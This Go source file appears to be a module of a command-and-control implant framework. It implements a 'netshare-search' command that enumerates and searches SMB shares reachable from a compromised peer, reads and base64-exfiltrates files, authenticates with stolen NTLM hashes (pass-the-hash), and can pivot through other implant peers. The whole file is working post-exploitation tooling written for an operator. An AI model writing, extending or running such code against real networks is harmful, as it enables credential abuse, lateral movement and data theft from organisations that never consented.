//go:build !nocap_lateral

package command

import (
	"context"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"path"
	"strconv"
	"strings"
	"time"

	"internal/sync-mesh/pkg/lateral"
	"internal/sync-mesh/pkg/node"
)

// NetshareSearchCommand enumerates and searches SMB network shares reachable
// from the peer, analogous to smbloot: it lists shares, browses directories,
// searches recursively by name pattern, and previews or downloads files. It
// authenticates over NTLMv2 and supports pass-the-hash.
//
// Rest-gaps (honest): NTLMv2 only (no Kerberos here — use the krb5/proxychains
// path for ticket-based auth); "get" is capped so it previews/exfils small
// files rather than streaming large ones (use download/BOF for bulk); share
// discovery relies on the server exposing NetShareEnumAll — where that RPC is
// blocked, pass explicit --share names.
type NetshareSearchCommand struct {
	node *node.Node // may be nil; only required for --via
}

func NewNetshareSearchCommand(n *node.Node) *NetshareSearchCommand {
	return &NetshareSearchCommand{node: n}
}

func (c *NetshareSearchCommand) Name() string { return "netshare-search" }
func (c *NetshareSearchCommand) Description() string {
	return "enumerate/search SMB shares (shares|ls|cat|get|tree|search; NTLMv2 + pass-the-hash)"
}

// netshareArgs holds the parsed invocation.
type netshareArgs struct {
	host    string
	creds   lateral.SMBCreds
	port    int
	action  string
	share   string
	path    string
	pattern string
	depth   int
	max     int
	viaCSV  string
}

// netshareResult is the JSON envelope returned to the operator. Only the fields
// relevant to the action are populated. The credential is never included.
type netshareResult struct {
	Host    string               `json:"host"`
	Action  string               `json:"action"`
	Shares  []string             `json:"shares,omitempty"`
	Entries []lateral.ShareEntry `json:"entries,omitempty"`
	Content string               `json:"content,omitempty"`
	File    *netshareFile        `json:"file,omitempty"`
}

type netshareFile struct {
	Path string `json:"path"`
	Size int    `json:"size"`
	Data string `json:"data"` // base64
}

// Execute parses "<host> <user> <secret> [flags]" and runs the requested action.
func (c *NetshareSearchCommand) Execute(ctx context.Context, rawArgs string) (string, error) {
	a, err := parseNetshareArgs(rawArgs)
	if err != nil {
		return "", err
	}
	hops, err := parseVia(c.node, a.viaCSV)
	if err != nil {
		return "", err
	}
	a.creds.Dialer = smbDialerFor(c.node, hops)

	// Bound the whole operation so a hung/filtered target cannot wedge the agent.
	ctx, cancel := context.WithTimeout(ctx, 90*time.Second)
	defer cancel()

	res := netshareResult{Host: a.host, Action: a.action}
	switch a.action {
	case "shares":
		names, err := lateral.SMBEnumShares(ctx, a.host, a.port, a.creds)
		if err != nil {
			return "", err
		}
		res.Shares = names

	case "ls":
		if a.share == "" {
			return "", fmt.Errorf("ls needs --share <name> (optionally --path <dir>)")
		}
		entries, err := lateral.SMBList(ctx, a.host, a.port, a.creds, a.share, a.path)
		if err != nil {
			return "", err
		}
		res.Entries = entries

	case "tree":
		if a.share == "" {
			return "", fmt.Errorf("tree needs --share <name>")
		}
		entries, err := lateral.SMBSearch(ctx, a.host, a.port, a.creds, lateral.SearchOptions{
			Shares: []string{a.share}, Pattern: "", MaxDepth: a.depth, MaxHits: a.max,
		})
		if err != nil {
			return "", err
		}
		res.Entries = entries

	case "search":
		var shares []string
		if a.share != "" {
			shares = []string{a.share}
		}
		entries, err := lateral.SMBSearch(ctx, a.host, a.port, a.creds, lateral.SearchOptions{
			Shares: shares, Pattern: a.pattern, MaxDepth: a.depth, MaxHits: a.max,
		})
		if err != nil {
			return "", err
		}
		res.Entries = entries

	case "cat":
		if a.share == "" || a.path == "" {
			return "", fmt.Errorf("cat needs --share <name> --path <file>")
		}
		content, err := lateral.SMBCat(ctx, a.host, a.port, a.creds, a.share, a.path, 64*1024)
		if err != nil {
			return "", err
		}
		res.Content = content

	case "get":
		if a.share == "" || a.path == "" {
			return "", fmt.Errorf("get needs --share <name> --path <file>")
		}
		data, err := lateral.SMBGet(ctx, a.host, a.port, a.creds, a.share, a.path, 5*1024*1024)
		if err != nil {
			return "", err
		}
		res.File = &netshareFile{Path: a.path, Size: len(data), Data: base64.StdEncoding.EncodeToString(data)}

	default:
		return "", fmt.Errorf("unknown action %q (want: shares|ls|cat|get|tree|search)", a.action)
	}

	out, _ := json.Marshal(res)
	return string(out), nil
}

// parseNetshareArgs parses "<host> <user> <secret> [--flags]". The first three
// tokens are positional; a secret of "-" means a null/guest session. The action
// defaults to "search" when a --pattern is given, otherwise "shares".
func parseNetshareArgs(rawArgs string) (netshareArgs, error) {
	toks := strings.Fields(rawArgs)
	if len(toks) < 3 {
		return netshareArgs{}, fmt.Errorf("usage: netshare-search <host> <user> <pass|nthash|-> " +
			"[--domain D] [--port 445] [--action shares|ls|cat|get|tree|search] " +
			"[--share S] [--path P] [--pattern GLOB] [--depth N] [--max N] [--via PEER[,PEER...]]")
	}
	a := netshareArgs{host: toks[0], port: 445, depth: 4, max: 500}
	pass, hash := lateral.ParseSMBSecret(toks[2])
	a.creds = lateral.SMBCreds{User: toks[1], Password: pass, Hash: hash}

	rest := toks[3:]
	actionSet := false
	for i := 0; i < len(rest); i++ {
		flag := rest[i]
		next := func() (string, error) {
			if i+1 >= len(rest) {
				return "", fmt.Errorf("%s needs a value", flag)
			}
			i++
			return rest[i], nil
		}
		var err error
		var v string
		switch flag {
		case "--domain":
			if v, err = next(); err == nil {
				a.creds.Domain = v
			}
		case "--port":
			if v, err = next(); err == nil {
				if a.port, err = strconv.Atoi(v); err != nil {
					err = fmt.Errorf("invalid --port %q", v)
				}
			}
		case "--action":
			if v, err = next(); err == nil {
				a.action = v
				actionSet = true
			}
		case "--share":
			if v, err = next(); err == nil {
				a.share = v
			}
		case "--path":
			if v, err = next(); err == nil {
				a.path = v
			}
		case "--pattern":
			if v, err = next(); err == nil {
				a.pattern = v
			}
		case "--depth":
			if v, err = next(); err == nil {
				if a.depth, err = strconv.Atoi(v); err != nil {
					err = fmt.Errorf("invalid --depth %q", v)
				}
			}
		case "--max":
			if v, err = next(); err == nil {
				if a.max, err = strconv.Atoi(v); err != nil {
					err = fmt.Errorf("invalid --max %q", v)
				}
			}
		case "--via":
			if v, err = next(); err == nil {
				a.viaCSV = v
			}
		default:
			return netshareArgs{}, fmt.Errorf("unknown flag %q", flag)
		}
		if err != nil {
			return netshareArgs{}, err
		}
	}

	if !actionSet {
		if a.pattern != "" {
			a.action = "search"
		} else {
			a.action = "shares"
		}
	}
	// Normalise a Windows-style path so callers can paste either separator.
	a.path = strings.TrimLeft(strings.ReplaceAll(a.path, "\\", "/"), "/")
	if a.path != "" {
		a.path = path.Clean(a.path)
	}
	return a, nil
}
